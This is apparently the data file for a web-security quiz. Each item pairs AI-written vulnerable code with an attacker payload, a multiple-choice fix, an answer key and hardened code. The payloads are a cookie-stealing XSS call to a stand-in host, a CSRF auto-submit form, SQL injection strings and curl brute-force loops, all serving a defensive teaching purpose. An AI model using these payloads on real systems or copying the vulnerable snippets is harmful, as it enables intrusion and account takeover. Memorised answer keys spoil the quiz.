export type ThreatCategory = 'xss' | 'csrf' | 'sqli' | 'ratelimit';

export interface SecurityChallenge {
  id: string;
  category: ThreatCategory;
  difficulty: 'Essential' | 'Intermediate' | 'Advanced';
  title: string;
  aiContext: string;
  vulnerableCode: string;
  codeLang: string;
  attackerPayload: string;
  attackerImpact: string;
  question: string;
  options: string[];
  correctIndex: number;
  explanation: string;
  hardenedCode: string;
  aiPromptTip: string;
}

export interface ThreatCategoryMeta {
  id: ThreatCategory;
  label: string;
  shortLabel: string;
  tagline: string;
  description: string;
  accentClass: string;
}

export const THREAT_CATEGORIES: ThreatCategoryMeta[] = [
  {
    id: 'xss',
    label: 'XSS Prevention',
    shortLabel: 'XSS',
    tagline: 'Stop injected scripts from running in users’ browsers',
    description:
      'Catch unsafe HTML injection, dangerous javascript: links, raw DOM writes, and unguarded markdown previews in AI-written frontends.',
    accentClass: 'text-[#e54d2e]',
  },
  {
    id: 'csrf',
    label: 'CSRF Defense',
    shortLabel: 'CSRF',
    tagline: 'Block other websites from forging actions as your logged-in users',
    description:
      'Audit state-changing GET routes, cookie-authenticated endpoints, wildcard CORS headers, and missing Origin / CSRF token checks.',
    accentClass: 'text-sky-600 dark:text-sky-400',
  },
  {
    id: 'sqli',
    label: 'SQL Injection',
    shortLabel: 'SQLi',
    tagline: 'Keep user input completely separate from database commands',
    description:
      'Spot string-interpolated queries, unsafe template literals, dynamic ORDER BY loopholes, and unparameterized bulk deletes.',
    accentClass: 'text-emerald-600 dark:text-emerald-400',
  },
  {
    id: 'ratelimit',
    label: 'Rate Limiting & Bots',
    shortLabel: 'Redis Tokens',
    tagline: 'Throttle automated bot floods atomically across servers using Redis',
    description:
      'Replace fragile in-memory counters and spoofable headers with atomic Redis token buckets, TTL keys, and server-verified bot challenge tokens.',
    accentClass: 'text-amber-600 dark:text-amber-400',
  },
];

export const SECURITY_CHALLENGES: SecurityChallenge[] = [
  // ==================== XSS (4) ====================
  {
    id: 'sec-xss-1',
    category: 'xss',
    difficulty: 'Essential',
    title: 'Raw HTML injection in a profile bio',
    aiContext: 'AI rendered a user-editable profile bio inside a React card so line breaks would look formatted.',
    vulnerableCode: `function ProfileBio({ bio }: { bio: string }) {\n  return (\n    <div\n      className="bio-card"\n      dangerouslySetInnerHTML={{ __html: bio }}\n    />\n  );\n}`,
    codeLang: 'tsx',
    attackerPayload: `<img src="x" onerror="fetch('https://evil.example/steal?d='+document.cookie)" />`,
    attackerImpact:
      'Anyone viewing this profile automatically executes the attacker’s JavaScript inside their browser session.',
    question: 'What is the cleanest mitigation to stop XSS here while keeping the bio readable?',
    options: [
      'Render `{bio}` as normal React text (with CSS `whitespace-pre-wrap` for line breaks) instead of `dangerouslySetInnerHTML`',
      'Strip only the word `<script>` with `.replace("<script>", "")` and keep `dangerouslySetInnerHTML`',
      'Hide the bio card with CSS `overflow: hidden`',
      'Convert the bio to uppercase before passing it to `__html`',
    ],
    correctIndex: 0,
    explanation:
      'React automatically escapes text inside `{bio}` so tags display harmlessly as text. Regex or `.replace("<script>", "")` is easily bypassed using `<img onerror=...>` or `<svg onload=...>`.',
    hardenedCode: `function ProfileBio({ bio }: { bio: string }) {\n  return (\n    <p className="bio-card whitespace-pre-wrap">\n      {bio}\n    </p>\n  );\n}`,
    aiPromptTip:
      'Remove dangerouslySetInnerHTML in ProfileBio and render {bio} as plain React text with whitespace-pre-wrap.',
  },
  {
    id: 'sec-xss-2',
    category: 'xss',
    difficulty: 'Essential',
    title: 'Malicious javascript: URL in user link',
    aiContext: 'AI added a "Visit Website" button on each user’s public portfolio card.',
    vulnerableCode: `function PortfolioLink({ websiteUrl }: { websiteUrl: string }) {\n  return (\n    <a href={websiteUrl} target="_blank" rel="noreferrer">\n      Visit website\n    </a>\n  );\n}`,
    codeLang: 'tsx',
    attackerPayload: `javascript:alert('Session hijacked on ' + document.domain)`,
    attackerImpact:
      'React escapes text children, NOT dangerous URL schemes inside `href` — clicking the link runs attacker JavaScript!',
    question: 'How should you harden dynamic `href` attributes supplied by users?',
    options: [
      'Parse the URL and allow ONLY `https:` or `http:` protocols before rendering the link (fallback to `#` or plain text)',
      'Wrap `{websiteUrl}` in `encodeURI()` — that removes `javascript:` automatically',
      'Add `rel="noopener"` because `noopener` blocks `javascript:` URLs',
      'Check `websiteUrl.length < 200`',
    ],
    correctIndex: 0,
    explanation:
      'Neither `encodeURI` nor `rel="noopener"` blocks the `javascript:` scheme. Parsing with `new URL()` and checking `parsed.protocol === "https:" || parsed.protocol === "http:"` eliminates unsafe link schemes completely.',
    hardenedCode: `function safeHref(raw: string): string | null {\n  try {\n    const u = new URL(raw.trim());\n    return u.protocol === 'https:' || u.protocol === 'http:' ? u.href : null;\n  } catch {\n    return null;\n  }\n}`,
    aiPromptTip:
      'Validate websiteUrl with new URL() in PortfolioLink and only render the <a> tag when protocol is https: or http:.',
  },
  {
    id: 'sec-xss-3',
    category: 'xss',
    difficulty: 'Intermediate',
    title: 'Unsafe innerHTML in a live search banner',
    aiContext: 'AI wrote a quick vanilla JS helper to show "Showing results for: <query>" from the URL.',
    vulnerableCode: `const params = new URLSearchParams(window.location.search);\nconst q = params.get("q") || "";\ndocument.getElementById("banner").innerHTML =\n  "Showing results for: <strong>" + q + "</strong>";`,
    codeLang: 'js',
    attackerPayload: `?q=</strong><svg onload="alert(document.domain)">`,
    attackerImpact:
      'This is Reflected XSS: an attacker sends a victim a link containing a crafted `?q=` parameter and executes code in the victim’s browser.',
    question: 'Which rewrite completely prevents Reflected XSS in this DOM update?',
    options: [
      'Create the `<strong>` node with `document.createElement("strong")` and assign `q` via `.textContent`',
      'Use `document.write()` instead of `innerHTML`',
      'Keep `innerHTML` but trim spaces with `q.trim()`',
      'Read `window.location.hash` instead of `window.location.search`',
    ],
    correctIndex: 0,
    explanation:
      'Assigning untrusted input to `.textContent` treats every character strictly as literal text — never parsed as HTML or executable tags.',
    hardenedCode: `const banner = document.getElementById("banner");\nbanner.textContent = "Showing results for: ";\nconst strong = document.createElement("strong");\nstrong.textContent = q;\nbanner.appendChild(strong);`,
    aiPromptTip:
      'Replace banner.innerHTML with document.createElement("strong") and textContent so URL query params are never parsed as HTML.',
  },
  {
    id: 'sec-xss-4',
    category: 'xss',
    difficulty: 'Advanced',
    title: 'Raw HTML passthrough in a Markdown preview',
    aiContext: 'AI added a Markdown comment editor and turned on raw HTML rendering so users could style tables.',
    vulnerableCode: `import { marked } from "marked";\n\nfunction CommentPreview({ markdown }: { markdown: string }) {\n  const html = marked.parse(markdown);\n  return <div dangerouslySetInnerHTML={{ __html: html }} />;\n}`,
    codeLang: 'tsx',
    attackerPayload: `Great post! <iframe src="javascript:alert(1)"></iframe>`,
    attackerImpact:
      'Standard Markdown parsers pass raw HTML tags straight through unless sanitized — letting commenters plant stored XSS for every visitor.',
    question: 'If your app genuinely needs rendered Markdown from users, what is the safest approach?',
    options: [
      'Render Markdown via a safe React AST renderer (like `react-markdown` with raw HTML disabled) OR sanitize the output with DOMPurify using strict allowlists',
      'Switch from `marked` to `JSON.stringify(markdown)` inside `innerHTML`',
      'Only block the `<script>` tag and allow `<iframe>` and `<svg>`',
      'Store the Markdown in `localStorage` first',
    ],
    correctIndex: 0,
    explanation:
      'Never trust raw HTML from a Markdown parser. Either render safely to React elements without raw HTML enabled, or pass generated HTML through a battle-tested sanitizer like DOMPurify.',
    hardenedCode: `import DOMPurify from "dompurify";\nimport { marked } from "marked";\n\nconst cleanHtml = DOMPurify.sanitize(marked.parse(markdown), {\n  ALLOWED_TAGS: ["p", "strong", "em", "code", "pre", "ul", "li", "a"],\n  ALLOWED_ATTR: ["href"],\n});`,
    aiPromptTip:
      'Do not render raw marked.parse() output into dangerouslySetInnerHTML; use react-markdown with raw HTML disabled or sanitize strictly with DOMPurify.',
  },

  // ==================== CSRF (4) ====================
  {
    id: 'sec-csrf-1',
    category: 'csrf',
    difficulty: 'Essential',
    title: 'State-changing action hidden inside a GET route',
    aiContext: 'AI created a quick endpoint so clicking a link deletes an item from the logged-in user’s account.',
    vulnerableCode: `// Express backend route using cookie session\napp.get("/api/project/delete", requireLogin, async (req, res) => {\n  await db.deleteProject(req.user.id, req.query.id);\n  res.json({ deleted: true });\n});`,
    codeLang: 'ts',
    attackerPayload: `<img src="https://yourapp.com/api/project/delete?id=42" width="0" height="0" />`,
    attackerImpact:
      'If a logged-in user merely visits an attacker’s webpage containing that hidden `<img>`, their browser automatically sends the GET request with cookies and wipes project 42!',
    question: 'What is the essential first fix for this Cross-Site Request Forgery loophole?',
    options: [
      'Never mutate data on `GET` — use `DELETE` or `POST`, plus require a CSRF token / verified `Origin` header (or `Authorization: Bearer` header)',
      'Rename the query parameter from `id` to `projectId`',
      'Return HTTP 204 instead of JSON',
      'Hide the delete button in CSS on mobile screens',
    ],
    correctIndex: 0,
    explanation:
      'HTTP `GET` requests must be strictly read-only because browsers fire them automatically for images, links, and prefetching. Mutations must use `POST`/`PUT`/`PATCH`/`DELETE` paired with CSRF protection.',
    hardenedCode: `app.delete("/api/projects/:id", requireLogin, verifyOriginAndCsrf, async (req, res) => {\n  await db.deleteProject(req.user.id, req.params.id);\n  res.json({ deleted: true });\n});`,
    aiPromptTip:
      'Change /api/project/delete from GET to DELETE /api/projects/:id and enforce server-side Origin/CSRF verification.',
  },
  {
    id: 'sec-csrf-2',
    category: 'csrf',
    difficulty: 'Essential',
    title: 'Cookie-based POST endpoint with no Origin or CSRF check',
    aiContext: 'AI wired up an email-change form backed by an automatic browser session cookie.',
    vulnerableCode: `app.post("/api/account/email", requireSessionCookie, async (req, res) => {\n  const { newEmail } = req.body;\n  await db.updateEmail(req.session.userId, newEmail);\n  res.json({ ok: true });\n});`,
    codeLang: 'ts',
    attackerPayload: `<form action="https://yourapp.com/api/account/email" method="POST">\n  <input name="newEmail" value="attacker@evil.example" />\n</form>\n<script>document.forms[0].submit();</script>`,
    attackerImpact:
      'An attacker’s page auto-submits a hidden HTML form to your backend; the browser attaches the victim’s session cookie automatically and hijacks their account email!',
    question: 'Which defense stops cross-site form submissions from hijacking cookie-authenticated `POST` routes?',
    options: [
      'Validate an unpredictable server-issued CSRF token (or check `Origin` matches your host + require a custom header like `X-Requested-With`) and set `SameSite` cookie flags',
      'Switch the form from `<form>` to `<div>` on the frontend',
      'Check `req.body.newEmail.includes("@")` on the server',
      'Disable HTTPS in development',
    ],
    correctIndex: 0,
    explanation:
      'Browsers send session cookies automatically across origins on plain HTML form posts, but another website cannot read your CSRF token or attach custom headers without explicit CORS permission.',
    hardenedCode: `function verifySameOrigin(req, res, next) {\n  const origin = req.headers.origin;\n  const allowed = "https://" + req.headers.host;\n  if (!origin || origin !== allowed || !req.headers["x-csrf-token"]) {\n    return res.status(403).json({ error: "Invalid request origin or CSRF token" });\n  }\n  next();\n}`,
    aiPromptTip:
      'Add Origin + CSRF token verification middleware to all cookie-authenticated POST/PUT/PATCH/DELETE routes.',
  },
  {
    id: 'sec-csrf-3',
    category: 'csrf',
    difficulty: 'Intermediate',
    title: 'Permissive CORS echoing every origin with credentials',
    aiContext: 'To quickly silence a browser CORS error during development, AI configured CORS to trust whichever `Origin` header arrives.',
    vulnerableCode: `app.use((req, res, next) => {\n  res.setHeader("Access-Control-Allow-Origin", req.headers.origin || "*");\n  res.setHeader("Access-Control-Allow-Credentials", "true");\n  next();\n});`,
    codeLang: 'ts',
    attackerPayload: `fetch("https://yourapp.com/api/private-notes", { credentials: "include" })\n  .then(r => r.json())\n  .then(data => exfiltrate(data));`,
    attackerImpact:
      'Echoing ANY `req.headers.origin` with `Allow-Credentials: true` lets ANY malicious website read private API responses and trigger authenticated mutations as your user!',
    question: 'How should you fix CORS on an authenticated backend?',
    options: [
      'Compare `req.headers.origin` against a strict server-side allowlist of your exact frontend domain(s), and never reflect unknown origins or `*` with credentials',
      'Keep reflecting `req.headers.origin` but add a 1-second delay',
      'Remove `Access-Control-Allow-Origin` only for `GET` requests',
      'Change `Allow-Credentials` to `"yes"`',
    ],
    correctIndex: 0,
    explanation:
      'Reflecting arbitrary origins with credentials completely disables the browser’s Same-Origin Policy. Only explicitly allowlisted frontend origins should receive credentialed CORS headers.',
    hardenedCode: `const ALLOWED_ORIGINS = new Set(["https://myapp.com", "http://localhost:3000"]);\napp.use((req, res, next) => {\n  const origin = req.headers.origin;\n  if (origin && ALLOWED_ORIGINS.has(origin)) {\n    res.setHeader("Access-Control-Allow-Origin", origin);\n    res.setHeader("Access-Control-Allow-Credentials", "true");\n    res.setHeader("Vary", "Origin");\n  }\n  next();\n});`,
    aiPromptTip:
      'Replace dynamic origin reflection with an explicit ALLOWED_ORIGINS Set and Vary: Origin header on authenticated endpoints.',
  },
  {
    id: 'sec-csrf-4',
    category: 'csrf',
    difficulty: 'Advanced',
    title: 'Bearer token vs. insecure cookie defaults in modern SPAs',
    aiContext: 'You are reviewing how an AI-built React SPA authenticates requests to `/api/billing/upgrade`.',
    vulnerableCode: `// Frontend stores token in a plain cookie with SameSite=None\n// Backend reads cookie without checking Origin or Authorization header\napp.post("/api/billing/upgrade", (req, res) => {\n  const token = req.cookies.session;\n  upgradePlan(verify(token).uid, req.body.plan);\n  res.json({ upgraded: true });\n});`,
    codeLang: 'ts',
    attackerPayload: `Cross-site POST from evil.example sends the SameSite=None session cookie automatically without JS needing to read it.`,
    attackerImpact:
      'Because `SameSite=None` cookies attach to cross-site POSTs, any third-party page can silently upgrade plans or spend credits unless the server verifies Origin/CSRF or uses an `Authorization: Bearer` header!',
    question: 'Why does sending a server-verified `Authorization: Bearer <token>` header (held in memory or managed SDK like Firebase Auth) naturally resist classic CSRF?',
    options: [
      'Browsers never attach `Authorization` headers automatically on cross-site form posts or image requests — only your app’s own JavaScript can add it',
      'Bearer tokens automatically encrypt SQL queries',
      'Authorization headers disable JavaScript on other tabs',
      'Browsers delete cookies whenever Bearer headers exist',
    ],
    correctIndex: 0,
    explanation:
      'Classic CSRF exploits credentials that the browser attaches *automatically* (like cookies). An explicit `Authorization: Bearer` header is never sent automatically by third-party forms, and if you do use cookies, always combine `HttpOnly; Secure` with strict Origin/CSRF checks.',
    hardenedCode: `app.post("/api/billing/upgrade", async (req, res) => {\n  const auth = req.headers.authorization || "";\n  if (!auth.startsWith("Bearer ")) return res.status(401).end();\n  const user = await verifyIdToken(auth.slice(7));\n  await upgradePlan(user.uid, req.body.plan);\n  res.json({ upgraded: true });\n});`,
    aiPromptTip:
      'Authenticate /api/billing/upgrade via a server-verified Authorization: Bearer token (or enforce Origin + CSRF token validation if cookies are required).',
  },

  // ==================== SQL INJECTION (4) ====================
  {
    id: 'sec-sqli-1',
    category: 'sqli',
    difficulty: 'Essential',
    title: 'String-interpolated login query bypass',
    aiContext: 'AI wrote a quick Python SQLite lookup to fetch a user record by email during sign-in.',
    vulnerableCode: `def find_user(con, email):\n    sql = f"SELECT id, email FROM users WHERE email = '{email}'"\n    return con.execute(sql).fetchone()`,
    codeLang: 'py',
    attackerPayload: `' OR '1'='1' --`,
    attackerImpact:
      'The query becomes `WHERE email = \'\' OR \'1\'=\'1\' --\'`, which matches the very first account in the database (often the Admin!) without knowing any valid email.',
    question: 'How do you make this SQL query 100% immune to SQL injection?',
    options: [
      'Pass `email` as a bound parameter tuple using a `?` placeholder: `con.execute("SELECT id, email FROM users WHERE email = ?", (email,))`',
      'Strip spaces from `email` with `email.replace(" ", "")`',
      'Use double quotes instead of single quotes inside the f-string',
      'Convert `email` to lowercase before putting it in the f-string',
    ],
    correctIndex: 0,
    explanation:
      'Parameterized queries send the SQL structure and user data through separate channels, so the database engine NEVER interprets user characters like `\'` or `--` as SQL commands.',
    hardenedCode: `def find_user(con, email):\n    sql = "SELECT id, email FROM users WHERE email = ?"\n    return con.execute(sql, (email,)).fetchone()`,
    aiPromptTip:
      'Replace the f-string SQL query in find_user with a parameterized ? placeholder and pass (email,) as the parameter tuple.',
  },
  {
    id: 'sec-sqli-2',
    category: 'sqli',
    difficulty: 'Essential',
    title: 'Template literal LIKE search in Node / PostgreSQL',
    aiContext: 'AI implemented a `/api/products?q=...` search route using JavaScript template strings.',
    vulnerableCode: `app.get("/api/products", async (req, res) => {\n  const q = req.query.q || "";\n  const result = await pool.query(\n    \`SELECT id, name FROM products WHERE name ILIKE '%\${q}%'\`\n  );\n  res.json(result.rows);\n});`,
    codeLang: 'ts',
    attackerPayload: `%' UNION SELECT id, password_hash FROM users --`,
    attackerImpact:
      'An attacker injects a `UNION SELECT` clause straight into the search bar and dumps the entire `users` table (including password hashes) into the JSON response!',
    question: 'What is the proper PostgreSQL parameterized fix for a `LIKE` / `ILIKE` search?',
    options: [
      'Use `$1` placeholder and pass `` [`%${q}%`] `` in the parameter array',
      'Put `q` inside `encodeURIComponent(q)` and keep the template literal',
      'Add `LIMIT 10` to the end of the template string',
      'Switch `ILIKE` to `=` inside the template literal',
    ],
    correctIndex: 0,
    explanation:
      'Wrap the `%` wildcards around the value in JavaScript (`%${q}%`) and bind the entire string safely via `$1` so SQL commands inside `q` are treated purely as search text.',
    hardenedCode: `app.get("/api/products", async (req, res) => {\n  const q = String(req.query.q || "");\n  const result = await pool.query(\n    "SELECT id, name FROM products WHERE name ILIKE $1",\n    [\`%\${q}%\`]\n  );\n  res.json(result.rows);\n});`,
    aiPromptTip:
      'Parameterize the ILIKE search in /api/products with $1 and pass [`%${q}%`] as the query parameter.',
  },
  {
    id: 'sec-sqli-3',
    category: 'sqli',
    difficulty: 'Intermediate',
    title: 'Dynamic ORDER BY column from a query string',
    aiContext: 'AI parameterized the `WHERE` filter properly, yet interpolated `req.query.sort` into `ORDER BY`.',
    vulnerableCode: `app.get("/api/tasks", requireLogin, async (req, res) => {\n  const sort = req.query.sort || "created_at";\n  const rows = await db.all(\n    \`SELECT id, title FROM tasks WHERE owner_id = ? ORDER BY \${sort}\`,\n    [req.user.id]\n  );\n  res.json(rows);\n});`,
    codeLang: 'ts',
    attackerPayload: `(CASE WHEN (SELECT 1 FROM users WHERE role='admin' LIMIT 1)=1 THEN id ELSE title END)`,
    attackerImpact:
      'SQL placeholders (`?` / `$1`) only work for *values*, NOT column names — so interpolating `sort` opens a hidden SQL injection backdoor right inside `ORDER BY`!',
    question: 'Since SQL `?` placeholders cannot bind column names, how do you safely support user sorting?',
    options: [
      'Map `req.query.sort` through a strict server-side allowlist object (e.g., `SORT_COLUMNS[sort] ?? "created_at"`) so only hardcoded column names ever touch SQL',
      'Check that `sort.length < 30`',
      'Wrap `${sort}` in single quotes inside `ORDER BY`',
      'Trust `req.query.sort` because the user is logged in',
    ],
    correctIndex: 0,
    explanation:
      'Whenever SQL requires a dynamic identifier (column name, sort direction `ASC`/`DESC`), map user input against a small hardcoded allowlist dictionary so arbitrary SQL can never enter the query.',
    hardenedCode: `const SORT_MAP: Record<string, string> = {\n  newest: "created_at DESC",\n  title: "title ASC",\n};\nconst orderSql = SORT_MAP[String(req.query.sort)] ?? "created_at DESC";\nconst rows = await db.all(\n  \`SELECT id, title FROM tasks WHERE owner_id = ? ORDER BY \${orderSql}\`,\n  [req.user.id]\n);`,
    aiPromptTip:
      'Map req.query.sort through a hardcoded SORT_MAP allowlist in /api/tasks so raw user input is never interpolated into ORDER BY.',
  },
  {
    id: 'sec-sqli-4',
    category: 'sqli',
    difficulty: 'Advanced',
    title: 'Bulk DELETE with joined IDs & missing ownership scope',
    aiContext: 'AI added a "Delete Selected Notes" feature that accepts an array of note IDs from the frontend.',
    vulnerableCode: `def bulk_delete(con, user_id, note_ids):\n    id_list = ",".join(str(i) for i in note_ids)\n    con.execute(f"DELETE FROM notes WHERE id IN ({id_list})")`,
    codeLang: 'py',
    attackerPayload: `note_ids = ["1) OR 1=1 --"]  # OR simply another user's note ID like [99]`,
    attackerImpact:
      'Double catastrophe: string-joining `note_ids` allows SQL injection to wipe the entire `notes` table, AND omitting `AND owner_id = ?` lets any user delete someone else’s notes!',
    question: 'Which fix closes BOTH the SQL injection loophole and the cross-user deletion bug?',
    options: [
      'Validate every ID as an integer, generate matching `?` placeholders (`",".join("?" for _ in clean_ids)`), AND include `AND owner_id = ?` in the parameterized query',
      'Use `str(note_ids)` directly inside the f-string',
      'Only check `len(note_ids) <= 50` before running the f-string',
      'Disable bulk delete on Tuesdays',
    ],
    correctIndex: 0,
    explanation:
      'Dynamic `IN (...)` clauses must generate one `?` placeholder per validated ID and bind all values as parameters — and every user-owned mutation must scope `AND owner_id = ?` server-side.',
    hardenedCode: `def bulk_delete(con, user_id, note_ids):\n    clean_ids = [int(i) for i in note_ids]\n    if not clean_ids:\n        return\n    marks = ",".join("?" for _ in clean_ids)\n    con.execute(\n        f"DELETE FROM notes WHERE owner_id = ? AND id IN ({marks})",\n        [user_id, *clean_ids],\n    )`,
    aiPromptTip:
      'In bulk_delete, validate note_ids as ints, build parameterized ? placeholders for IN (...), and add AND owner_id = ?.',
  },

  // ==================== RATE LIMITING & BOT MITIGATION (REDIS TOKENS) ====================
  {
    id: 'sec-ratelimit-1',
    category: 'ratelimit',
    difficulty: 'Intermediate',
    title: 'Atomic Redis token-bucket rate limiter & bot mitigation on login',
    aiContext:
      'AI added a quick rate limiter to `/api/auth/login` using a local JS `Map` and trusting the raw `X-Forwarded-For` header.',
    vulnerableCode: `const hits = new Map<string, number>();\n\napp.post("/api/auth/login", async (req, res) => {\n  const ip = String(req.headers["x-forwarded-for"] || req.ip);\n  const count = (hits.get(ip) ?? 0) + 1;\n  hits.set(ip, count);\n  if (count > 20) return res.status(429).json({ error: "Slow down" });\n  return handleLogin(req, res);\n});`,
    codeLang: 'ts',
    attackerPayload: `for i in {1..5000}; do\n  curl -s -X POST https://yourapp.com/api/auth/login \\\n    -H "X-Forwarded-For: 10.0.$((i/255)).$((i%255))" \\\n    -d '{"email":"victim@co.com","password":"guess_'$i'"}' &\ndone`,
    attackerImpact:
      'Bots bypass the limiter in 3 ways at once: rotating fake `X-Forwarded-For` headers, hitting multiple backend instances (each has its own empty `Map`), and racing concurrent requests while growing the `Map` forever until the server runs out of memory!',
    question:
      'How do you properly harden `/api/auth/login` with Redis token-bucket rate limiting and bot mitigation?',
    options: [
      'Use an atomic Redis Lua token bucket keyed by trusted `req.ip` + account identifier with TTL expiration, return `429` + `Retry-After`, and require a server-verified bot challenge token when tokens run low',
      'Keep the in-memory `Map` and call `hits.clear()` every 10 seconds',
      'Read `req.headers["user-agent"]` and block only requests that contain the word `"curl"`',
      'Store the request counter in `localStorage` on the user’s browser so the server stays stateless',
    ],
    correctIndex: 0,
    explanation:
      'An atomic Redis Lua script refills and deducts tokens in a single race-free operation shared across every server replica, auto-expires idle keys with TTL, keys on trusted proxy IP + target account (stopping IP-rotation credential stuffing), and pairs with a server-verified bot challenge token.',
    hardenedCode: `// Atomic Redis Lua token bucket (refill + consume in one race-free call)
const LUA_TOKEN_BUCKET = \`
  local key = KEYS[1]
  local cap, refillPerSec, now = tonumber(ARGV[1]), tonumber(ARGV[2]), tonumber(ARGV[3])
  local data = redis.call("HMGET", key, "tokens", "ts")
  local tokens = tonumber(data[1]) or cap
  local last = tonumber(data[2]) or now
  tokens = math.min(cap, tokens + (now - last) * refillPerSec)
  if tokens < 1 then return 0 end
  redis.call("HSET", key, "tokens", tokens - 1, "ts", now)
  redis.call("EXPIRE", key, 300)
  return 1
\`;

app.set("trust proxy", 1); // trust only your edge proxy, never raw spoofed headers
app.post("/api/auth/login", async (req, res) => {
  const emailKey = String(req.body.email || "").toLowerCase().trim();
  const allowed = await redis.eval(LUA_TOKEN_BUCKET, 1, \`rl:login:\${req.ip}:\${emailKey}\`, 10, 0.2, Date.now() / 1000);
  if (!allowed) {
    res.setHeader("Retry-After", "30");
    return res.status(429).json({ error: "Too many login attempts. Try again shortly." });
  }
  if (!(await verifyBotChallengeToken(req.body.botToken, req.ip))) {
    return res.status(403).json({ error: "Bot verification required." });
  }
  return handleLogin(req, res);
});`,
    aiPromptTip:
      'Replace the in-memory Map rate limiter on /api/auth/login with an atomic Redis Lua token bucket keyed by trusted req.ip + normalized email with TTL, return 429 with Retry-After, and verify a server-side bot challenge token.',
  },
  {
    id: 'sec-ratelimit-2',
    category: 'ratelimit',
    difficulty: 'Intermediate',
    title: 'Non-atomic Redis GET + SET token bucket race condition',
    aiContext:
      'AI moved the rate limiter into Redis, but implemented token consumption using two separate `redis.get` and `redis.set` calls.',
    vulnerableCode: `app.post("/api/coupon/redeem", requireAuth, async (req, res) => {\n  const key = \`rl:coupon:\${req.user.id}\`;\n  const tokens = Number((await redis.get(key)) ?? 5);\n  if (tokens < 1) return res.status(429).json({ error: "Rate limited" });\n  await redis.set(key, tokens - 1);\n  return redeemCoupon(req, res);\n});`,
    codeLang: 'ts',
    attackerPayload: `# Bot fires 25 concurrent POST requests at the exact same millisecond\nseq 1 25 | xargs -P25 -I{} curl -s -X POST https://yourapp.com/api/coupon/redeem \\\n  -H "Authorization: Bearer $TOKEN" -d '{"code":"WELCOME50"}'`,
    attackerImpact:
      'All 25 parallel requests read `tokens = 5` before ANY of them writes `4`! The bot slips 20+ extra redemptions past a 5-token limit and leaks Redis memory because no `EXPIRE` TTL was set.',
    question:
      'How do you eliminate the concurrent race condition AND prevent Redis keys from piling up forever?',
    options: [
      'Execute the token refill, check, decrement, and `EXPIRE` TTL inside a single atomic Redis Lua script (`EVAL` / `EVALSHA`)',
      'Add `setTimeout(..., 50)` between `redis.get` and `redis.set`',
      'Cache the Redis token count inside a global JavaScript variable',
      'Return HTTP `200 OK` with `{ limited: true }` instead of `429`',
    ],
    correctIndex: 0,
    explanation:
      'Redis executes a Lua script atomically as one indivisible command on its single-threaded event loop — no concurrent request can interleave between reading and decrementing tokens, and setting `EXPIRE` automatically cleans up idle buckets.',
    hardenedCode: `const REDEEM_LUA = \`
  local key = KEYS[1]
  local cap, refill, now, ttl = tonumber(ARGV[1]), tonumber(ARGV[2]), tonumber(ARGV[3]), tonumber(ARGV[4])
  local d = redis.call("HMGET", key, "t", "ts")
  local t = math.min(cap, (tonumber(d[1]) or cap) + (now - (tonumber(d[2]) or now)) * refill)
  if t < 1 then return 0 end
  redis.call("HSET", key, "t", t - 1, "ts", now)
  redis.call("EXPIRE", key, ttl)
  return 1
\`;

const ok = await redis.eval(REDEEM_LUA, 1, \`rl:coupon:\${req.user.id}\`, 5, 0.1, Date.now() / 1000, 600);
if (!ok) return res.status(429).set("Retry-After", "10").json({ error: "Too many attempts" });`,
    aiPromptTip:
      'Replace separate redis.get + redis.set calls in /api/coupon/redeem with a single atomic Redis Lua script that refills, checks, decrements tokens, and sets an EXPIRE TTL.',
  },
  {
    id: 'sec-ratelimit-3',
    category: 'ratelimit',
    difficulty: 'Advanced',
    title: 'Trusting a client-supplied bot-passed boolean flag',
    aiContext:
      'AI added a bot widget on the signup page and sent `{ humanVerified: true }` in the POST body to `/api/auth/signup`.',
    vulnerableCode: `app.post("/api/auth/signup", async (req, res) => {\n  if (!req.body.humanVerified) {\n    return res.status(403).json({ error: "Complete bot check first" });\n  }\n  return createUserAccount(req.body.email, req.body.password);\n});`,
    codeLang: 'ts',
    attackerPayload: `curl -X POST https://yourapp.com/api/auth/signup \\\n  -H "Content-Type: application/json" \\\n  -d '{"email":"bot9941@spam.test","password":"Pass123!","humanVerified":true}'`,
    attackerImpact:
      'Automated scrapers completely skip your browser widget and send `"humanVerified": true` directly via `curl`, creating thousands of fake accounts and burning email/SMS quotas.',
    question:
      'What is the proper server-side bot mitigation flow paired with Redis token limiting?',
    options: [
      'Require a single-use cryptographic bot challenge token from the client, verify it server-side with the provider’s secret key, enforce single-use replay rejection in Redis (`SETNX` + TTL), and rate-limit per trusted IP',
      'Rename the JSON field from `humanVerified` to `_isRealHumanFlag_v2` so bots cannot guess it',
      'Check `req.headers.referer` starts with your website URL',
      'Disable the Submit button in React for 3 seconds after page load',
    ],
    correctIndex: 0,
    explanation:
      'Never trust a client-supplied boolean or `Referer` header — both are trivially forged with `curl`. Verify the one-time challenge token server-side with your secret key, mark it used in Redis with `SET NX EX` to stop token replay, and pair it with a Redis token bucket.',
    hardenedCode: `app.post("/api/auth/signup", redisTokenLimiter("signup", 5, 0.05), async (req, res) => {\n  const token = String(req.body.challengeToken || "");\n  if (!token) return res.status(403).json({ error: "Missing bot challenge token" });\n\n  // Prevent replay of an already-spent challenge token in Redis\n  const fresh = await redis.set(\`bot:used:\${sha256(token)}\`, "1", "EX", 300, "NX");\n  if (!fresh) return res.status(403).json({ error: "Challenge token already used" });\n\n  const valid = await verifyChallengeWithSecret(token, req.ip);\n  if (!valid) return res.status(403).json({ error: "Bot verification failed" });\n\n  return createUserAccount(req.body.email, req.body.password);\n});`,
    aiPromptTip:
      'Remove the trusted humanVerified boolean on /api/auth/signup; verify a one-time bot challenge token server-side with your secret key, block token replay with Redis SET NX EX, and add a Redis token-bucket rate limiter.',
  },
];
